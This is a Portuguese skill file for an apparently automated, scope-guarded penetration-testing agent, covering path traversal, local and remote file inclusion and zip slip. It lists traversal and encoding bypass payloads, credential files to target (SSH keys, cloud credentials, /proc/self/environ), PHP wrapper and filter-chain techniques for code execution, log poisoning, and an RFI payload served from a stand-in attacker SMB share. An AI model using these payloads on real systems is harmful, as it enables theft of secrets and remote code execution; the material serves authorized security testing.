---
name: path-traversal-lfi-rfi
description: Caminho ou scheme controlado pelo usuário chegando ao IO - leitura de arquivo fora da raiz, LFI com wrappers, RFI, zip slip e escalada para execução de código
license: Apache-2.0
metadata:
  author: anubis
  category: exploit
---

# Path Traversal / LFI / RFI

> Uso autorizado apenas. Nada aqui vale fora do escopo/RoE carregado em
> ``anubis.guard``. Alvo fora de escopo, você para.

## Quando usar
Use quando a aplicação pega entrada do usuário para montar um caminho de arquivo ou
escolher um recurso a incluir. Tratamento ruim disso entrega leitura de arquivo sensível,
vazamento de config e de código-fonte, pivô de SSRF e execução de código. Trate todo
caminho, nome e scheme influenciado pelo usuário como hostil: normalize e prenda a uma
allowlist ou, melhor ainda, tire o controle do usuário sobre o caminho de vez (indexe por
ID e resolva server-side). Se a entrada toca `fopen`, `include`, `readFile`,
`sendFile`, `ZipEntry` ou renderização de template, essa é a classe.

## Pré-requisitos / escopo
- Engajamento autorizado e com escopo válido (``anubis.guard.scope``); confirme o alvo
  in-scope antes de qualquer teste.
- Sandbox de pé com `interactsh-client` (OAST) e proxy de evidência de pé. Tenha `ffuf`
  para varrer parâmetro e wordlist tipo a do SecLists (LFI-Jhaddix, file-inclusion).
- Perfil de ruído/budget definido. Leia arquivo canônico pequeno (`/etc/hosts`), prefira
  beacon OAST a shell pesado e evite DoS barulhento contra o filesystem (`/dev/random`,
  `/dev/zero`, device files que travam o leitor).

## Procedimento
Mapeie primeiro as operações de arquivo e onde a entrada se junta a um caminho. Os
parâmetros típicos são `file`, `path`, `template`, `include`, `page`, `view`, `download`,
`export`, `report`, `log`, `dir`, `theme`, `lang`, `locale`, `doc` e `img`; além deles,
olhe os pipelines de upload e conversão (renderizador de imagem/PDF, geração de
thumbnail, `ImageMagick`/`ffmpeg` que seguem path interno), extrator de arquivo
compactado, renderização de template server-side (PHP, Smarty, Twig, Blade) e os proxies e
servidores de arquivo estático (nginx, Apache, CDN) na frente dos handlers da app. Note
que a ordem de decodificação e normalização difere entre proxy/CDN e backend, então teste
os dois separados, principalmente para `%2f` e `%2e`: o que o nginx recusa o backend pode
decodificar de novo e aceitar.

Sonde a capacidade com uma base conhecida (`../../etc/hosts`, `C:\Windows\win.ini`) e
então varie as codificações e as brechas de normalização: `%2e%2e%2f`, `%252e%252e%252f`
(dupla URL), `..%2f`, `..%5c`, UTF-8 mal-formado (`%c0%ae`, `%c0%2e`), ponto e barra
Unicode (`\uff0e`, `\u2215`), colapso de segmento (`....//`, `..\\`, `././`,
`..../\`), ponto ou barra final e decodificação repetida. Teste aceitação de caminho
absoluto (`/etc/passwd`, `C:\...\hosts`) e as divergências de servidor:
`/static/..;/../etc/passwd` (o `..;` do Tomcat/Java), barra codificada e dupla
decodificação via upstream. A detecção vem direta (o corpo devolve o arquivo), por erro
(exceção ecoa o caminho canônico ou warning de `include()`), por OAST (wrapper remoto
dispara busca de saída) ou por efeito colateral (a extração grava fora do alvo, que você
confirma lendo o arquivo depois).

### Alvos e bypasses

Em Unix mire `/etc/passwd`, `/etc/hosts`, `.env`/`config.yaml` da app, chave SSH
(`~/.ssh/id_rsa`), credencial de cloud (`~/.aws/credentials`,
`/root/.config/gcloud`), `/proc/self/cmdline` e `/proc/self/environ`, e log de serviço;
em Windows, `win.ini`, `web.config`, config em `C:\ProgramData`, `C:\inetpub\logs` e log
da app; na própria app, template de código-fonte e segredo em dump de env e cache de
framework. Os bypasses de traversal se concentram em codificação (URL simples e dupla,
caixa mista, UTF-8 overlong, UTF-16), separador misto no Windows (`/` e `\`), diferença de
colapso de `//`/`\\`, truque com ponto (`....//`, ponto final, extensão válida anexada
mais null byte), injeção de caminho absoluto contornando os joins (`os.path.join` em
Python descarta o prefixo quando o segundo argumento começa com `/`), e divergência de
alias/root no servidor web (o `alias` do nginx sem barra final com `location` aninhada
deixa o `../` escapar; tente `/static../`, `/static/../etc/passwd` e variantes com `..;`).

### LFI, RFI e zip slip

Em LFI, os wrappers de PHP são o caminho mais produtivo:
`php://filter/convert.base64-encode/resource=index.php` lê o código-fonte sem executar,
`php://filter/read=string.rot13/resource=...` como alternativa, `zip://archive.zip#file.txt`,
`data://text/plain;base64,PD9waHAg...` (executa payload inline se `allow_url_include`
estiver on), e `expect://id` se a extensão estiver habilitada. O truque moderno sem log é
o `php_filter_chain`: encadear filtros de conversão (`convert.iconv.*`) para gerar PHP
arbitrário byte a byte a partir de um LFI puro, resultando em RCE sem precisar de arquivo
poluído (use um gerador de filter chain). Quando só há leitura de include, escale por:
envenenamento de log ou de sessão (injete payload de templating/PHP no `User-Agent` ou em
campo gravado no log de acesso/erro ou no arquivo de sessão e depois inclua o arquivo);
inclusão do nome temporário de upload antes da realocação (corra contra o cleanup com os
scanners de PHP, vetor de race `php://filter` + upload); e leitura de `/proc/self/environ`
ou de cache de framework. Truncamento por null byte (`%00`) ainda cai em stack PHP antiga
(< 5.3.4). Procure resolução dinâmica de template a partir de entrada do usuário
(theme/lang/template) em `include`/`require` do PHP, em Smarty/Twig/Blade, em
Java/JSP/FreeMarker/Velocity e nas engines `ejs`/`handlebars`/`pug` do Node, porque LFI em
engine de template vira SSTI e então RCE.

RFI exige inclusão remota habilitada (`allow_url_include` e `allow_url_fopen` no PHP) ou
um fetcher customizado que faz `eval`/executa o conteúdo buscado, servindo também de ponte
SSRF-para-execução. Hospede um payload mínimo que prove execução, prefira beacon OAST ou
saída determinística a shell pesado, e encadeie com upload ou envenenamento de log quando
a inclusão remota estiver desligada. Dá para servir o payload via `http://`, `ftp://` ou
SMB (`\\attacker\share\shell.php`) no Windows. Em zip slip, entrada com `../` ou caminho
absoluto no nome do arquivo escapa do diretório de extração: teste zip, tar, tgz e 7z,
confira o tratamento de symlink (entrada que é link apontando para fora) e a canonização
antes da escrita, e o impacto vai de sobrescrever config/template a soltar webshell em
diretório servido pela web.

### Fluxo e validação

Ordem prática: inventarie as operações de arquivo; identifique os joins de entrada (base
mais usuário, carga de include/template, fetcher, destino de extração); sonde a
normalização (separador, codificação, dupla decodificação, caixa, ponto e barra final);
compare o comportamento do servidor web com o da aplicação; e escale de exposição
(leitura) para influência (escrita, extração, inclusão) e então para execução (cadeia de
wrapper, filter chain ou engine de template).

Para validar, mostre uma leitura mínima com traversal provando acesso fora da raiz
(`/etc/hosts`) e um controle dentro da raiz no mesmo endpoint (um arquivo legítimo que o
endpoint deveria servir); para LFI, a inclusão de arquivo local benigno ou a saída de
`php://filter` (base64 de `index.php`); para RFI, a busca remota via OAST ou saída
controlada, sem payload destrutivo; para zip slip, um compactado com entrada `../` e a
escrita fora do alvo (arquivo marcador lido de volta). Forneça caminho antes/depois, as
requests exatas e hash/tamanho do conteúdo. Descarte como falso positivo: caminho virtual
que não mapeia para o filesystem (conteúdo vem de banco ou object storage); caminho
canonizado e preso a allowlist/raiz; wrapper desabilitado com template constante; e
extrator que sanitiza o caminho e impõe o diretório de destino.

## Evidência a capturar
- Par request/response HTTP verbatim do proxy, com o controle dentro da raiz e a leitura
  com traversal no mesmo endpoint,
- o conteúdo fora da raiz, a saída de `php://filter`, o beacon OAST do RFI ou o arquivo
  marcador escrito fora do alvo no zip slip,
- caminho antes/depois e hash/tamanho para reprodutibilidade.

## Saída esperada
Findings verificados (``verified``/``reproducible``) com severidade, CVSS, classe OWASP e
evidência vinculada, escalando de leitura para execução sempre que a cadeia se sustentar
com prova mínima e reversível.
